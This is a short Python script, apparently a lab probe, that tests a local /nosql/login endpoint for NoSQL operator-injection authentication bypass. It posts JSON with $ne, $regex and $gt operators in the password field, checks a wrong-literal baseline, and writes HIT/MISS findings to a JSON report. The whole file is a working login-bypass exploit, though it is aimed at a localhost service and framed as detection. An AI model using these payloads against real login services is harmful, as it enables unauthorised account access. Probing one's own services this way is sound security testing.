#!/usr/bin/env python3
"""
nosql_probe.py -u http://127.0.0.1:18087 [--user admin] [--out out-nosql]

NoSQL 操作符注入探测（stdlib only）：登录接口把 JSON 对象值当操作符解释——
{"pass": {"$ne": "x"}} 只要不是真密码就通过；$regex/$gt 同理。
基线：错误字面量密码必须失败（证明判别不是恒真）。
"""
import argparse, http.client, json, os, sys, urllib.parse


def post_json(host, port, path, obj):
    conn = http.client.HTTPConnection(host, port, timeout=10)
    try:
        body = json.dumps(obj)
        conn.request("POST", path, body=body, headers={"Content-Type": "application/json"})
        r = conn.getresponse()
        return r.status, r.read().decode("utf-8", "ignore")
    finally:
        conn.close()


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("-u", "--url", required=True)
    ap.add_argument("--user", default="admin")
    ap.add_argument("--out", default="out-nosql")
    args = ap.parse_args()
    u = urllib.parse.urlparse(args.url if "//" in args.url else "http://" + args.url)
    host, port = u.hostname or "127.0.0.1", u.port or 80
    findings = []

    cases = [
        ("$ne 绕过", {"user": args.user, "pass": {"$ne": "definitely-wrong"}}),
        ("$regex 绕过", {"user": args.user, "pass": {"$regex": "^."}}),
        ("$gt 绕过", {"user": args.user, "pass": {"$gt": "\u0000"}}),
        ("基线：错误字面量必须失败", {"user": args.user, "pass": "wrong-literal-pass"}),
    ]
    for name, payload in cases:
        st, body = post_json(host, port, "/nosql/login", payload)
        is_baseline = name.startswith("基线")
        ok = (st == 200) if not is_baseline else (st != 200)
        findings.append({"check": name, "verdict": "HIT" if ok else "MISS",
                         "evidence": ("status=" + str(st) + " body=" + body[:90])})

    hits = sum(1 for f in findings if f["verdict"] == "HIT")
    os.makedirs(args.out, exist_ok=True)
    with open(os.path.join(args.out, "report.json"), "w", encoding="utf-8") as f:
        json.dump({"target": args.url, "findings": findings, "hits": hits}, f, ensure_ascii=False, indent=1)
    for f in findings:
        print(f["verdict"] + " " + f["check"] + " - " + f["evidence"])
    print("SUMMARY hits=%d/%d" % (hits, len(findings)))
    return 0 if hits >= 3 else 1


if __name__ == "__main__":
    sys.exit(main())